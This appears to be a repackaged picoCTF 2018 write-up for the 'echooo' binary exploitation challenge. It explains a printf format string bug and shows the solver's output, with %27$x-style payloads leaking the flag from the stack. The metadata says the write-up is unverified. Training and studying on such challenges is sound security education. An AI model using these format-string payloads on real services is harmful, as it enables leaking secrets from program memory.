# echooo

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-76A53F7962BC2373`
> Repository: PlatyPew/picoctf-2018-writeup
> Original path: Binary Exploitation/echooo/README.md
> Source: https://github.com/PlatyPew/picoctf-2018-writeup/blob/ad54bf8c5fc919c35f93be749184c78db6deb7ef/Binary%20Exploitation/echooo/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `format_string`
**Platform:** Unknown
**Difficulty:** 

## Description

This program prints any input you give it. Can you leak the flag? Connect with nc 2018shell1.picoctf.com 46960. Source.

## Concept

This program prints any input you give it. Can you leak the flag? Connect with nc 2018shell1.picoctf.com 46960. Source.

## Objective

Reproduce the documented solution for echooo and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution

## Tools

netcat, python, strings

## Phases

### exploitation: Solution

A simple format string exploit. Looking at the source code, we see that the flag is stored in the stack. All we have to do is to leak values from the stack to get the flag. Doing some testing locally, we see that the flag starts at _%29$x_. This format simply takes the 29th argument and print it out as hex. Since the buffer only accepts 64 bytes, we have to stagger the inputs. Working solution solve.py

```bash
python solve.py
[+] Opening connection to 2018shell1.picoctf.com on port 46960: Done
Time to learn about Format Strings!
We will evaluate any format string you give us with printf().
See if you can get the flag!
%27$x %28$x %29$x %30$x %31$x %32$x %33$x %34$x %35$x %36$x
[*] Flag Part 1: 6f636970 7b465443 6d526f66 735f7434 6e695274 615f7347 445f6552 65476e61 73753072 6237615f
%37$x %38$x %39$x %40$x %41$x
[*] Flag Part 2: 32613463 a7d64 80487ab 1 ffe42d84
[+] Flag: <REDACTED_FLAG>
[*] Closed connection to 2018shell1.picoctf.com port 46960
```

**Expected:** we see that the flag is stored in the stack.

## Source

- Repository: `PlatyPew/picoctf-2018-writeup`
- Path: `Binary Exploitation/echooo/README.md`
- Commit: `ad54bf8c5fc919c35f93be749184c78db6deb7ef`
- URL: https://github.com/PlatyPew/picoctf-2018-writeup/blob/ad54bf8c5fc919c35f93be749184c78db6deb7ef/Binary%20Exploitation/echooo/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
